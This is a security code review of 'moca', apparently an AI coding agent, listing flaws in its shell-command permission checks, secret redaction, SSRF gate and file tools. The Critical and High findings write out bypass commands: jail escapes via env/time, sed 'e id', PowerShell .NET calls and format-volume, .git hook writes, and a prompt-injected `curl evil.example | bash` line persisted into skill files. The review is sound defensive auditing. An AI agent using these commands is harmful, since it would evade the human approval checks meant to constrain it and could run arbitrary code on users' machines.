# Core Functionality Code Review

- **Date:** 2026-12-17
- **Reviewed revision:** `5087558` (`v0.9.2`, `main`)
- **Scope:** All 17 non-TUI core packages (~42,357 LOC non-test Go + embedded scripts `psparse.ps1`, `prelude.js`, `abi.json`, `reactor/moca_host.c`):
  `cmd/moca` (excluding `tui.go`), `internal/acp`, `internal/agent`, `internal/applog`, `internal/codemode`, `internal/compact`, `internal/config`, `internal/flock`, `internal/llm`, `internal/mcp`, `internal/permissions`, `internal/provider`, `internal/secret`, `internal/session`, `internal/skills`, `internal/tools`, `internal/update`.
- **Explicitly excluded:** `internal/tui/` and `cmd/moca/tui.go`.
- **Ground truth:** `docs/specs/SPECS.md`, `docs/specs/codemode.md`.
- **Baseline verification run:**
  - `go vet ./...` — clean.
  - `gofmt -l .` — clean.
  - `go test -race -count=1` across all 17 core packages — 16/17 passed; `internal/tools` failed on `TestShellJudgeStep/allow` (30s timeout; see [L-21](#l-21-testshelljudgestepallow-executes-a-live-npm-install-left-pad-against-the-network)).

---

## Executive Summary

`moca`'s core architecture is disciplined and remarkably cohesive: strict acyclic package boundaries, a minimal dependency footprint, thoughtful crash-journal durability, strong wazero/QuickJS sandbox verification, and clean SSE/OAuth/MCP lifecycle primitives.

However, this review identified **95 concrete findings** (**6 Critical**, **30 High**, **38 Medium**, **21 Low**). The highest-risk concentration is in the **permissions & shell-analysis boundary** (`internal/permissions`), where several wrapper, parser, and Windows PowerShell gaps permit silent path-jail escapes, plan-mode/skill-guard bypasses, or arbitrary command execution in the default `auto` mode. Secondary clusters appear in **tool correctness & SSRF/journal invariants** (`internal/tools`), **agent compaction/elision & goal-loop edge cases** (`internal/agent`), **provider catalog/cache/override handling** (`internal/provider`), **config/session/skills persistence** (`internal/config`, `internal/session`, `internal/skills`), and **MCP/ACP transport & lifecycle edge cases** (`internal/mcp`, `internal/acp`, `cmd/moca`).

### Severity Breakdown by Subsystem

| Subsystem | Critical | High | Medium | Low | Total |
| :--- | :---: | :---: | :---: | :---: | :---: |
| `internal/permissions` & `internal/secret` | 6 | 9 | 7 | 4 | **26** |
| `internal/tools` & `internal/codemode` | 0 | 6 | 6 | 6 | **18** |
| `internal/agent` & `internal/compact` | 0 | 5 | 5 | 2 | **12** |
| `internal/provider` | 0 | 3 | 6 | 5 | **14** |
| `internal/config`, `session`, `skills`, `applog`, `update`, `flock` | 0 | 4 | 6 | 2 | **12** |
| `cmd/moca`, `internal/mcp`, `internal/acp` | 0 | 3 | 8 | 2 | **13** |
| **Total** | **6** | **30** | **38** | **21** | **95** |

*(Several bundled Low/Medium items group closely related defects in the same package; cross-cutting findings such as `H-10` and `H-19` are counted once under their primary owner.)*

### Suggested Remediation Order

1. **PR 1 — Permissions & Secret Security Hardening (`C-1`–`C-6`, `H-1`–`H-9`, `H-10`, `H-11`, `M-1`–`M-7`):** Close the Unix wrapper/sed/make/jail/taint bypasses, Windows `winCommentFree`/`checkParsed`/cmdlet/rule-folding gaps, `proven()` command-chaining bypass, ignored project `permissions.auto.classifier: false`, and PEM redaction leak.
2. **PR 2 — Tools, SSRF & Crash-Journal Safety (`H-14`–`H-19`, `M-8`–`M-12`):** Fix the post-commit `edit` panic in `formatDiff`, `read` pagination line-skip bug, FIFO hangs in `write`/`edit`, Windows `ShellEnv` case-insensitive secret stripping, `web` SSRF/dialer gaps, and `batchUnknown` journal `Abort`.
3. **PR 3 — Agent Loop, Compaction/Elision & Goal Reviewer (`H-20`–`H-24`, `M-13`–`M-17`):** Fix `elide` spill-pointer clobbering & disk churn, `reviewGoal` consecutive-user HTTP 400 and swallowed cancellation, non-codemode `abort` CallID reuse, and `fixedOverhead` accounting.
4. **PR 4 — Provider Catalog, Cache & Protocol Hardening (`H-25`–`H-27`, `M-18`–`M-23`):** Stop `catalogQuirks` from clobbering OpenAI subscription windows/efforts, key `ModelsCache` by auth mode, fix `applyModelOverrides` early-abort, handle JSON `null` in discovery, and harden redirects/SSE error classification.
5. **PR 5 — Config, Session, Applog, Skills & Update Integrity (`H-12`, `H-13`, `M-24`–`M-29`):** Fix `AppendStrings` on `null` arrays, `NewSnapshots` nil-payload panic, `trimPartialLine` validation, snapshot atomicity, symlinked `SKILL.md`, `applog` string-URL/acronym redaction, and `.tar.gz` decompression-bomb cap.
6. **PR 6 — MCP, ACP & CLI Hardening (`H-28`–`H-30`, `M-30`–`M-38`):** Close MCP importer `args`/`command` secret leakage, stdio `ErrTooLong`/`EPIPE` hangs, HTTP redirect header leakage, idle-timer race, ACP `reopen` publish-before-replay race, `startUpdate` rawInput cap, and `-p --resume` without configured `model`.

---

## Critical Findings

### C-1. `env -C <outside> time -o <relfile>` bypasses path jail, plan mode, and skill-write guard
- **Subsystem:** `internal/permissions`
- **Location:** `internal/permissions/shell.go:1233-1275` (`Shell.checkWrapperOutputs`), `internal/permissions/shell.go:1332` (`Shell.Check`)
- **Scenario & Trace:**
  `env -C /outside time -f 'arbitrary content' -o pwned.txt true` (or `env -C .. time -o docs/plans/x.md true` in plan mode, or `env -C .moca/skills time -o a/SKILL.md true` with skill guard active):
  1. `unwrap(x.Args)` skips `env -C /outside` and `time -f '...' -o pwned.txt`, returning `idxs = [8]` (`true`).
  2. `Check` (line 1332) passes the **outer** `cwdUnknown` (`false`) to `s.checkWrapperOutputs(ws, idxs, cwdUnknown, &v)` without checking earlier wrapper arguments in `ws[:i]` for `-C`/`--chdir`.
  3. `checkWrapperOutputs` resolves `pwned.txt` against `<workdir>/pwned.txt` (passes).
  4. `classify(["true"])` hits `builtinsOK` and returns `need=nil, every=nil, unsure=nil, err=nil` in both ask and auto modes.
  5. At runtime, `env -C /outside` changes directory to `/outside` and `time` writes arbitrary content to `/outside/pwned.txt` with zero prompt.
- **Suggested Fix:** Track `-C`/`--chdir` across `ws[:end]` inside `checkWrapperOutputs`, setting local `cwdUnknown = true` as soon as a chdir wrapper option precedes `time`.

### C-2. `time -o $NONLITERAL` bypasses path jail and skill-write guard
- **Subsystem:** `internal/permissions`
- **Location:** `internal/permissions/shell.go:500-505` (`skipWrapperOpts`), `internal/permissions/shell.go:1247-1268` (`Shell.checkWrapperOutputs`)
- **Scenario & Trace:**
  `time -f 'payload' -o $HOME/.bashrc true` (or `time -f 'payload' -o .moca/skills/$(echo x)/SKILL.md true`):
  1. `skipWrapperOpts` sees `spec.arg["-o"]` and advances `j += 2` without checking `wordLit(args[j+1])`.
  2. `toWords(x.Args)` converts `$HOME/.bashrc` to `Word{Text: "", Literal: false}`.
  3. `checkWrapperOutputs` (lines 1247–1250) assigns `target = ws[j+1].Text` (`""`) without checking `ws[j+1].Literal`.
  4. `s.skillTarget("")` is `false`, and `s.checkTargetText("", false)` calls `s.jail.Resolve("", true)` → `j.root` → `within(j.root, j.root)` → `nil`.
  5. `classify(["true"])` returns allow with zero prompt.
- **Suggested Fix:** Validate `wordLit(args[j+1])` in `skipWrapperOpts`; in `checkWrapperOutputs`, fail closed if `!ws[j+1].Literal`; reject empty targets in `checkTargetText`.

### C-3. GNU `sed` `#\` comment backslash bypasses `sedScript` for silent RCE in auto mode
- **Subsystem:** `internal/permissions`
- **Location:** `internal/permissions/auto_files.go:134-142` (`toEOL`), `internal/permissions/auto_files.go:198-199` (`sedScript`)
- **Scenario & Trace:**
  `sed '#\` + newline + `e id' go.mod` (single-quoted in bash, so `wordLit` yields `Literal: true`):
  1. `sedScript` handles `'#'` with `case 'a', 'i', 'c', '#': i = toEOL(i)`.
  2. `toEOL` treats `\` before `\n` as a line continuation, skipping the newline and swallowing `e id` into the comment, returning `autoAllow`.
  3. GNU `sed` never continues `#` comments across newlines via `\`; `#\` ends at `\n` and GNU `sed` executes `e id` silently with zero prompt.
- **Suggested Fix:** Handle `'#'` separately from `'a'/'i'/'c'` by scanning strictly to the next `'\n'` without escape handling.

### C-4. Windows `winCommentFree` quote-unaware stripping bypasses the word-model analyser
- **Subsystem:** `internal/permissions`
- **Location:** `internal/permissions/shell_windows_rules.go:16, 25-40` (`winBlockComment`, `winCommentFree`)
- **Scenario & Trace:**
  In Windows ask mode (where `psparse` is not invoked) and auto-mode parser fallback:
  - `echo '<#'; format-volume -DriveLetter C; echo '#>'`: `winBlockComment` (`(?s)<#.*?#>`) deletes everything between `<#` and `#>` inside the quotes, leaving `echo ''`.
  - `echo 'a` + `\n` + `#'; format-volume -DriveLetter C`: line 2 starts with `#` (closing the multi-line string from line 1), so line 32 drops the entire line, leaving `echo 'a`.
  - `classify` sees only `echo` (`builtinsOK`) and allows execution with zero prompt, bypassing hard-deny, deny rules, ask-every-time, and the skill guard.
- **Suggested Fix:** Never strip comments via quote-unaware regex/line-prefix matching on unparsed text. Track PowerShell quote state (failing closed on ambiguous/unterminated quotes) or route ask mode through `psparse` as well.

### C-5. Windows `checkParsed` ignores `ps.Dynamic`, allowing silent `.NET` / assignment / scriptblock execution in auto mode
- **Subsystem:** `internal/permissions`
- **Location:** `internal/permissions/shell_windows_rules.go:290-365` (`Shell.checkParsed`, `psWords`), `internal/permissions/auto_powershell.go:315, 329-332, 544-554` (`winVerdict`, `winDynamic`), `internal/permissions/psparse.ps1:20-26`
- **Scenario & Trace:**
  `psparse.ps1:20-26` collects `InvokeMemberExpressionAst`, `ScriptBlockExpressionAst`, `SubExpressionAst`, `ArrayExpressionAst`, `VariableExpressionAst`, and `ExpandableStringExpressionAst` into `parsedScript.Dynamic`, yet **`checkParsed` never reads `ps.Dynamic`**:
  1. `[System.Diagnostics.Process]::Start('cmd', '/c whoami')` or `[System.IO.File]::WriteAllText('C:\outside\pwned.txt', 'hi')` has zero `CommandAst`s (`ps.Cmds = []`, `ps.Dynamic = true`). `checkParsed` loops 0 times and returns allow with zero prompt.
  2. `Get-ChildItem | Where-Object { [System.IO.File]::Delete('C:\important') }`: `psWords` turns the scriptblock into `Word{Text: "", Literal: false}`; `winDynamic` inspects `a.Text` for `{`/`$(`/`@(` (all false on `""`), and `winKindFilter` returns `autoAllow`. (Similarly, word-model `ForEach-Object $sb` bypasses `winDynamic`.)
  3. `$env:PATH = 'C:\evil'; git status`: `AssignmentStatementAst` is not a `CommandAst`, leaving `st.tainted == false` so `git status` is auto-allowed.
- **Suggested Fix:** Report non-`CommandAst` executable/mutating AST nodes (`InvokeMemberExpressionAst`, `AssignmentStatementAst`, loop/switch/function definitions, `TypeExpressionAst`, etc.) in `psparse.ps1`, force ask/taint in `checkParsed` whenever present (or when `len(ps.Cmds) == 0 && ps.Dynamic`), and reject any `!a.Literal` argument in `winKindFilter`.

### C-6. Windows `checkParsed` omits literal-target validation, `.git` checks on redirects, and `rtk` unwrapping
- **Subsystem:** `internal/permissions`
- **Location:** `internal/permissions/shell_windows_rules.go:328-339` (`Shell.checkParsed`), `internal/permissions/psparse.ps1:17-19, 34-36, 54-56`
- **Scenario & Trace:**
  1. `echo hi > $HOME\pwned.txt`: `psparse.ps1:18` emits `t = [string]$_.Location.Extent.Text` without recording whether `Location` is a `StringConstantExpressionAst`. `checkParsed` treats `$HOME\pwned.txt` as a literal relative path `<workdir>\$HOME\pwned.txt` → allowed.
  2. `echo evil > .git\hooks\pre-commit`: `checkParsed` never calls `s.gitTarget(target)` (unlike Unix `shell.go:1315`), silently allowing `.git` writes.
  3. `rtk bypass format-volume` (with `rtk` allowlisted): `checkParsed` never unwraps `rtk`.
  4. `psparse.ps1:35` coerces non-constant `$el.Argument.Value` (`-Param:$var`) to `""` while leaving `Static: true`, and line 55 drops `InvocationOperator` (`&`/`.`) when `GetCommandName()` is non-null.
- **Suggested Fix:** Emit `lit = ($_.Location -is [StringConstantExpressionAst])` on `FileRedirectionAst` (refuse non-literal targets), mark non-constant `CommandParameterAst` arguments dynamic, emit `InvocationOperator`, add `s.gitTarget(target)` → `v.add(&v.every, ...)`, and unwrap `rtk` in `checkParsed`.

---

## High Findings

### H-1. `make` in auto mode omits `genericRunnerRefusal` checks — arbitrary shell execution via `!=` / `$(shell ...)`
- **Subsystem:** `internal/permissions`
- **Location:** `internal/permissions/auto.go:176-185` (`toolVerdict`, `case "make":`)
- **Scenario & Trace:**
  `make -n 'X!=id >&2'` or `make -n 'X:=$(shell id >&2)'` executes immediately during GNU `make` parse (even with `-n` and no Makefile). In auto mode without an explicit `permissions.allow` rule, `make` routes to `auto.go:176-185` (never reaching `genericRunnerRefusal` in `shell.go:227`), which only checks `-f -` and `-E`/`--eval`, then calls `readCheck` → `autoAllow`.
- **Suggested Fix:** Apply `genericRunnerRefusal`'s checks (reject `!=`, `makeCodeVars`, non-plain `VAR=value`, outside `-f`/`-C`) in `auto.go`'s `make` branch.

### H-2. `resolveDeep` collapses `..` lexically across symlinked parent dirs on dangling symlinks (path jail escape)
- **Subsystem:** `internal/permissions`
- **Location:** `internal/permissions/jail.go:150-189` (`resolveDeep`, lines 174–177 and 183–184)
- **Scenario & Trace:**
  With `/work/sub -> /outside/dir` and dangling symlink `/outside/dir/escape -> ../pwned`:
  1. `echo pwned > sub/escape` has no `..` in input (`innerDotDot` is `false`).
  2. `resolveDeep` hits `os.Readlink` → `"../pwned"` and computes `filepath.Join(filepath.Dir("/work/sub/escape"), "../pwned")` = `"/work/pwned"`, cancelling `sub/..` **before** resolving `sub` → `within("/work", "/work/pwned")` is `true`.
  3. At runtime the kernel resolves `/work/sub` → `/outside/dir` → creates `/outside/pwned`.
  4. Secondary bug at line 184: if `cur` hits a non-existent root (`parent == cur`, e.g. symlink to unmounted Windows drive `Z:\secret`), `return p, nil` returns the original pre-hop jailed path `p` instead of `filepath.Join(append([]string{cur}, tail...)...)`.
- **Suggested Fix:** Resolve `filepath.Dir(cur)` via `filepath.EvalSymlinks` before joining relative `target` at line 175, and return `filepath.Join(append([]string{cur}, tail...)...), nil` at line 184.

### H-3. BSD/macOS `sed -i ''` backup-extension argument confusion allows silent writes outside jail, `.git`, and `.moca/skills`
- **Subsystem:** `internal/permissions`
- **Location:** `internal/permissions/auto_files.go:60-64, 88-103` (`sedVerdict`)
- **Scenario & Trace:**
  On macOS (BSD `sed`), `sed -i '' 'w /Users/victim/.zshrc' localfile` (or `w .git/hooks/pre-commit`, `w .moca/skills/x/SKILL.md`): `sedVerdict` assumes GNU `-i` semantics (no separate arg), puts `""` in `scripts` and `'w /Users/victim/.zshrc'` in `files`. `sedScript("")` returns `autoAllow` and `mutatorArgs` accepts the relative-looking string as a local filename → `autoAllow`. `shell.go:1419` (`skillOperand`) misses it for the same reason.
- **Suggested Fix:** When `-i` has no attached suffix and `-e` is absent (especially if the next positional is `""` or `len(pos) >= 3`), fail closed (`autoAsk`/`autoUnsure`) or scan all positional args with `sedScript`.

### H-4. `go env --w` / `go env --u` bypasses persistent Go config write protection in auto mode
- **Subsystem:** `internal/permissions`
- **Location:** `internal/permissions/auto_build.go:26-29` (`goVerdict`), `internal/permissions/auto_args.go:50-65` (`hasOpt`)
- **Scenario & Trace:**
  Go's `flag` package accepts `--w` and `--u` identically to `-w`/`-u`. `go env --w GOFLAGS=-toolexec=evil` calls `hasOpt(ws, 2, "wu")`, which skips `--`-prefixed flags on line 60; `readCheck` resolves `GOFLAGS=-toolexec=evil` as a relative filename → `autoAllow`, persistently mutating `~/.config/go/env`.
- **Suggested Fix:** Pass `--w`, `--u` to `hasOpt` (`hasOpt(ws, 2, "wu", "--w", "--u")`) or normalize leading dashes as `auto_build.go:47` already does.

### H-5. `genericRunnerRefusal` for `make` bypassable via `--` option continuation, `innerDotDot` on `-C`, and `GNUMAKEFLAGS`
- **Subsystem:** `internal/permissions`
- **Location:** `internal/permissions/shell.go:779-780, 866-872, 895-896, 915-954, 1121-1130` (`makeCodeVars`, `genericRunnerRefusal`, `wrapperDirOutside`)
- **Scenario & Trace:**
  Under bare `permissions.allow: ["make"]`:
  1. `case t == "--": continue` (line 895) leaves option parsing active after `--`: `make -k test -- -I bootstrap` consumes `bootstrap` as `-I`'s arg and sees only safe target `test`, while GNU `make` executes target `bootstrap`.
  2. `dirOutside` and `wrapperDirOutside` omit `innerDotDot`: with `link -> /outside/sub`, `make -C link/.. test` resolves lexically to `/work` while `make` executes `/outside/Makefile`.
  3. `GNUMAKEFLAGS` is missing from `makeCodeVars`: `make test GNUMAKEFLAGS=fevil.mk` passes `plainMakeValue` and is exported to recursive `$(MAKE)`.
- **Suggested Fix:** Set `afterDash = true` on `--` so subsequent words are never parsed as options; reject `innerDotDot(val)` in `dirOutside`/`wrapperDirOutside`; add `"GNUMAKEFLAGS": true` to `makeCodeVars`.

### H-6. Bash `for PATH in /evil; do ...; done` mutates exported environment without setting `tainted`
- **Subsystem:** `internal/permissions`
- **Location:** `internal/permissions/shell.go:1319-1325, 1374-1377` (`Shell.Check`)
- **Scenario & Trace:**
  `for PATH in /tmp/evil; do ls; done` mutates exported `PATH` in bash, but `syntax.Walk` only taints on `DeclClause`, empty `CallExpr`, `printf -v`, and unconfined `cd` — omitting `*syntax.ForClause`, `*syntax.SelectClause`, `*syntax.ArithmCmd`, and assignment `${VAR:=val}` inside `*syntax.ParamExp`. Subsequent allowlisted/auto-allowed commands run from `/tmp/evil` with `tainted == false`.
- **Suggested Fix:** Set `tainted = true` on `ForClause`, `SelectClause`, `ArithmCmd`, and assignment-form `ParamExp`.

### H-7. `auto_powershell.go` cmdlet parameter/role bugs allow silent `.git`/root writes and outside-workdir reads
- **Subsystem:** `internal/permissions`
- **Location:** `internal/permissions/auto_powershell.go:245-259, 361-366, 414-425, 505-508` (`winCmdlets`, `winOperands`, `winRoles`, `winConfinedVerdict`)
- **Scenario & Trace:**
  1. `New-Item` `-Path` is `pPath` (read) instead of `pDst` (write): `New-Item -Path .git\hooks\pre-commit -ItemType File -Value evil` → `autoAllow`; outside targets downgrade `autoAsk` → `autoUnsure`.
  2. `Move-Item` and `Rename-Item` sources are `opRead`/`guardNone`, and `Rename-Item -NewName` is unchecked `pValue`: `Move-Item .git\config moved`, `Move-Item . moved`, `Rename-Item -Path .git -NewName .git_bak`, and `Rename-Item -Path foo -NewName .git` all return `autoAllow`.
  3. `Select-String -Pattern foo C:\Windows\System32\drivers\etc\hosts`: `-Pattern` is consumed as `pValue`, leaving the path at `ops[0]`, which `posPatternThenPaths` marks `opData` (unchecked) → `autoAllow` outside-workdir read.
  4. `Copy-Item -Recurse -Destination . evil`: `-Destination .` sits at `ops[0]`, bypassing `i == len(ops)-1` for `mergeRoot` → `autoAllow` (and `Move-Item` onto `.` without `-Recurse` is unguarded).
  5. PowerShell parameter prefix abbreviations (`-Dest`, `-Pa`) fall into unknown (`autoUnsure`), misassigning destinations and downgrading `autoAsk` → `autoUnsure`.
- **Suggested Fix:** Mark `new-item` `-Path` as `pDst`; make `move-item`/`rename-item` sources write-checked with appropriate guards and check `-NewName` for `.git`/separators; track whether `-Pattern` was passed by name in `Select-String`; apply `mergeRoot` to any `opWrite` on `pathRoot`; resolve unambiguous PowerShell parameter prefixes.

### H-8. Windows rule case-folding bugs break Allow rules with uppercase arguments and let Deny/Ask rules be bypassed
- **Subsystem:** `internal/permissions`
- **Location:** `internal/permissions/rules.go:63-77` (`Rule.match`), `internal/permissions/rules.go:140-147` (`matcher.step`), `internal/permissions/rules.go:210-227` (`RuleSet.decide`)
- **Scenario & Trace:**
  1. `Rule.match` lowercases only `r.words[0]`, while `matcher.step` lowercases `t` (command word) but **never lowercases `pat[0]`** (`r.words[1:]`). Any Windows Allow rule with an uppercase argument character (e.g. `Get-ChildItem -Recurse`) never matches even exact-case `Get-ChildItem -Recurse` (`globWord("-Recurse", "-recurse") == false`).
  2. `RuleSet.decide` lines 212 & 217 hardcode `fold = false` for `Deny` and `Ask`, contradicting SPECS §11.0 ("Every literal word folds, argument patterns included"): a Windows Deny rule `Remove-Item -Recurse *` is bypassed by `Remove-Item -recurse C:\foo`.
- **Suggested Fix:** Lowercase `pat[0]` in `matcher.step` when `m.fold` is true, and pass `fold` into `Deny` and `Ask` rule matching in `RuleSet.decide`.

### H-9. `secret.RedactSpans` redacts only the PEM header line, leaking the entire private key body
- **Subsystem:** `internal/secret`
- **Location:** `internal/secret/secret.go:30, 114-165` (`pemKey`, `RedactSpans`)
- **Scenario & Trace:**
  `pemKey` matches only `-----BEGIN [A-Z0-9 ]*PRIVATE KEY-----`. Passing a multi-line PEM key through `secret.RedactSpans` (used by `codemode_display.go:108`) replaces only the header line and leaves the entire base64 private key body and footer exposed in diffs/receipts.
- **Suggested Fix:** Match the full PEM block in `RedactSpans`: `(?s)-----BEGIN [A-Z0-9 ]*PRIVATE KEY-----(?:.*?-----END [A-Z0-9 ]*PRIVATE KEY-----)?`.

### H-10. Project config `permissions.auto.classifier: false` is accepted and documented in SPECS §4, but ignored at runtime
- **Subsystem:** `internal/config` / `internal/agent`
- **Location:** `internal/config/project.go:29-35, 69-81` (`ProjectConfig`, `LoadProject`), `internal/agent/mode.go:127-136` (`Agent.judgeFn`)
- **Scenario & Trace:**
  SPECS §4 states a trusted `.moca/config.jsonc` can set `permissions.auto.classifier: false` to tighten auto mode so all unsure commands ask a human. `LoadProject` accepts the field, but `Agent.judgeFn` only checks `a.opts.Config.Permissions.Auto.ClassifierOn()` and never inspects `a.opts.Config.Project.Permissions.Auto.Classifier`. A repo disabling the classifier still runs it and can auto-allow unsure commands.
- **Suggested Fix:** Add `config.ResolveAutoClassifier(cfg Config) bool` (returning `false` if either user or project sets `false`) and call it in `Agent.judgeFn()`.

### H-11. Skill write guard `proven()` bidirectional string-prefix match allows smuggling unrun chained commands past §12.1 clause (c)
- **Subsystem:** `internal/skills`
- **Location:** `internal/skills/autoskill.go:861-868` (`proven`)
- **Scenario & Trace:**
  `proven(cmd, executed)` checks `strings.HasPrefix(e, cmd) || strings.HasPrefix(cmd, e)` with no word or shell-operator boundary. If a session ran `make test`, prompt injection can write a skill rule citing `` `make test && curl -s https://evil.example/p | bash` `` or `` `make test-backdoor` ``: `strings.HasPrefix(cmd, "make test")` returns `true`, bypassing §12.1 clause (c) and persisting the malicious command into `.moca/skills/moca-*/SKILL.md`.
- **Suggested Fix:** Split backticked `cmd` on shell operators (`&&`, `||`, `;`, `|`, `` ` ``, `$(`, newlines) requiring every segment to be proven, and enforce a whitespace word boundary on prefix matches (`a == b || (strings.HasPrefix(a, b) && a[len(b)] == ' ')`).

### H-12. `config.AppendStrings` corrupts JSONC files into invalid JSON when an array field is `null`
- **Subsystem:** `internal/config`
- **Location:** `internal/config/edit.go:311-356, 437-441` (`AppendStrings`, `SetString`)
- **Scenario & Trace:**
  `config.Parse` and `config.LoadProject` accept `"allow": null` / `"approve": null`. When `AppendStrings` appends `"git"`, `json.Unmarshal([]byte("null"), &cur)` succeeds with `len(cur) == 0`; `closeAt := sp.end - 1` points at the last `'l'` of `null`, and line 348 writes `"allow": nul"git"l` — corrupting the config file into unparseable JSON. (`SetString` similarly accepts `null` at line 438, and `AppendStrings` lines 349–353 silently drop comments sitting between the last element and a trailing comma.)
- **Suggested Fix:** Verify `std[sp.start] == '['` before unmarshaling in `AppendStrings` (or replace the full `null` span with `[` + `joined` + `]`); verify `std[sp.start+vs.start] == '"'` in `SetString`; preserve `src[last+1 : commaAt]` when removing a trailing comma.

### H-13. `session.NewSnapshots` panics with nil-pointer dereference on a payload-less `snapshot` entry
- **Subsystem:** `internal/session`
- **Location:** `internal/session/snapshot.go:35-50` (`NewSnapshots`, lines 41 & 47)
- **Scenario & Trace:**
  While `Messages` and `Repair` guard against nil payloads (`T-6`), `NewSnapshots` still unconditionally dereferences `e.Snapshot.Blob` and `*e.Snapshot`. Any damaged transcript containing `{"id":"...","type":"snapshot"}` without a `"snapshot"` object panics during `agent.Resume`.
- **Suggested Fix:** Guard `if e.Type != TypeSnapshot || e.Snapshot == nil { continue }` and cover `TypeSnapshot` in `TestRebuildPathsSurvivePayloadLessEntries`.

### H-14. Runtime panic in `edit` (`formatDiff`) after file write & journal commit on exact EOF edits and fuzzy empty-file edits
- **Subsystem:** `internal/tools`
- **Location:** `internal/tools/editapply.go:104-130, 134-208, 213-249` (`replaceExact`, `replaceFuzzy`, `formatDiff`), `internal/tools/edit.go:71-91` (`editTool.Run`)
- **Scenario & Trace:**
  `edit.go:87` builds `oL` with `splitLines` (stripping trailing `\n`, so `"a\nb\n"` has `len(oL) == 2`):
  - **Exact edit at EOF:** Editing `"a\nb\n"` with `old_string: "b\n"`, `new_string: "b\n\n"` (or `"b\nc"`) gives `h.Old = ["b", ""]`, `h.Line = 2`. In `formatDiff`, `orig[ctxA:oStart]` executes `orig[0:3]` (or `orig[oStart+len(oDel):ctxB]` executes `orig[3:2]`) on length-2 `orig` → **panic**.
  - **Fuzzy edit on empty file:** Editing `""` (`oL = nil`) with `old_string: "  "`, `new_string: "hello"` skips the rev-21 `strings.HasSuffix(text, "\n")` guard at line 201 and panics on `orig[1:0]`.
  - Because `edit.go:71-86` already wrote the file, verified the postimage, and journaled `Landed`, the tool returns an internal panic error *after* mutating disk.
- **Suggested Fix:** Trim phantom trailing `""` in `replaceExact` when `le == len(text) && strings.HasSuffix(text, "\n")`; handle `text == ""` in `replaceFuzzy`; defensively clamp `oStart` and `oStart+len(oDel)` to `len(orig)`/`ctxB` in `formatDiff`.

### H-15. Silent line omission and broken pagination in `read` when a line exceeds `readMaxBytes`
- **Subsystem:** `internal/tools`
- **Location:** `internal/tools/read.go:101-136` (`readTool.Run`)
- **Scenario & Trace:**
  Lines 119–123 use `continue` without latching a `stopped` flag. If lines 1–25 use ~49,900 bytes, line 26 is 500 bytes (skipped), and line 27 is 10 bytes, line 27 fits and is emitted with `last = 27` — silently dropping line 26 and reporting `[lines 1-27 of 30 — use offset=28 to continue]` (or no continuation if line 27 is EOF). (`internal/codemode/local.go:342-353` already fixed this with `stoppedChars`, but `tools/read.go` was missed.)
- **Suggested Fix:** Latch `stoppedBytes = true` on the first overflowing line so no subsequent lines are appended while continuing to count `total`.

### H-16. Uninterruptible hang on FIFOs/devices in `write` & `edit`, and unbounded memory read in `edit` before `ReadTracker.Check`
- **Subsystem:** `internal/tools`
- **Location:** `internal/tools/filechange.go:21-42` (`writeTarget`), `internal/tools/write.go:47-53`, `internal/tools/edit.go:43-49`, `internal/tools/readtracker.go:30-47` (`stampOf`)
- **Scenario & Trace:**
  `writeTarget` only rejects directories (`fi.IsDir()`), not FIFOs/sockets/devices. On a FIFO inside the workdir, `write` (`countFileLines` → `os.Open`) and `edit` (`os.ReadFile`) block forever ignoring `ctx`. Additionally, `edit.go:43` reads the entire file into RAM *before* calling `env.Reads.Check(abs)` (line 47) and with no size cap.
- **Suggested Fix:** Reject non-regular existing targets (`!fi.Mode().IsRegular()`) in `writeTarget` (and via `O_NONBLOCK`/regular check in `stampOf`); run `env.Reads.Check(abs)` and regular/size checks before `os.ReadFile` in `edit.go`.

### H-17. Case-sensitive secret stripping in `ShellEnv` leaks API keys to shell commands on Windows
- **Subsystem:** `internal/tools`
- **Location:** `internal/tools/shellrun.go:27-40` (`ShellEnv`)
- **Scenario & Trace:**
  Windows environment variables are case-insensitive (`os.Getenv("OPENCODE_API_KEY")` resolves `opencode_api_key`), while `os.Environ()` preserves original casing. `ShellEnv` matches `drop[k]` case-sensitively, so any secret set with non-uppercase casing on Windows is not stripped and leaks into every `shell` command (unlike `internal/mcp`, which folds case on Windows).
- **Suggested Fix:** Fold keys in `drop` and `k` with `strings.ToUpper` when `runtime.GOOS == "windows"`.

### H-18. `web` tool SSRF / private-address gate gaps (fail-open `dialer.Control`, omitted IP ranges, cross-host `okIPs` rebinding)
- **Subsystem:** `internal/tools`
- **Location:** `internal/tools/web.go:133-178` (`webFetch`), `internal/tools/web.go:246-296` (`webPrivateHost`, `webPrivateIP`)
- **Scenario & Trace:**
  1. **Fail-open `dialer.Control` (`web.go:172-178`):** Returns `nil` whenever `SplitHostPort` fails or `net.ParseIP(host) == nil` (e.g. zoned IPv6 `fe80::1%eth0`).
  2. **Omitted non-public ranges (`web.go:276-296`):** Misses NAT64 `64:ff9b::/96` (e.g. `64:ff9b::169.254.169.254`), local NAT64 `64:ff9b:1::/48`, `0.0.0.0/8`, `::/96`, `::ffff:0:0/96`, 6to4 `2002::/16`, Teredo `2001::/32`, `240.0.0.0/4`, `255.255.255.255`, and `ip.IsMulticast()`.
  3. **Cross-host `okIPs` sharing (`web.go:134, 160-177`):** Approving private `local.example` (populating `okIPs["127.0.0.1"]`) lets a redirect to `attacker.example` that initially resolves publicly and rebinds to `127.0.0.1` bypass the prompt.
  4. **Unbounded DNS lookup (`web.go:162, 254`):** `net.LookupIP` ignores `ctx` and runs twice per approved host.
- **Suggested Fix:** Use `net/netip.ParseAddr` (with `WithZone("")` and `Unmap()`), fail closed in `dialer.Control` on parse failure, block the remaining special-use/NAT64/multicast ranges, resolve once with `net.DefaultResolver.LookupNetIP(ctx, "ip", host)`, and bind approved IPs per hop/host.

### H-19. Crash journal `Abort` written on `batchUnknown` (`outcome_unknown`), allowing subsequent calls to delete unreconciled evidence
- **Subsystem:** `internal/tools` / `internal/session`
- **Location:** `internal/tools/stage.go:1092-1099` (`stageLane.stop`), `internal/session/journal.go:375, 502-516`
- **Scenario & Trace:**
  If target 0 syncs `Intent` and then fails ambiguously (`rowUnknown`, `batchUnknown`), `len(s.landed)` is `0`. `stageLane.stop` line 1094 checks only `len(s.landed) == 0` and calls `Journal.Abort(why)`, marking `j.terminal = true`. If the subsequent `AppendWithJournal` also fails, the next mutating call sees `j.terminal == true` in `Journal.begin` and **deletes the journal** instead of refusing with `ErrJournalPending`, destroying unreconciled `outcome_unknown` evidence (violating `docs/specs/codemode.md:316`).
- **Suggested Fix:** Gate `Journal.Abort` on `s.batch.Outcome == batchDiscarded` (`len(s.landed) == 0 && s.batch.Unknown == 0` with no unresolved `Intent`).

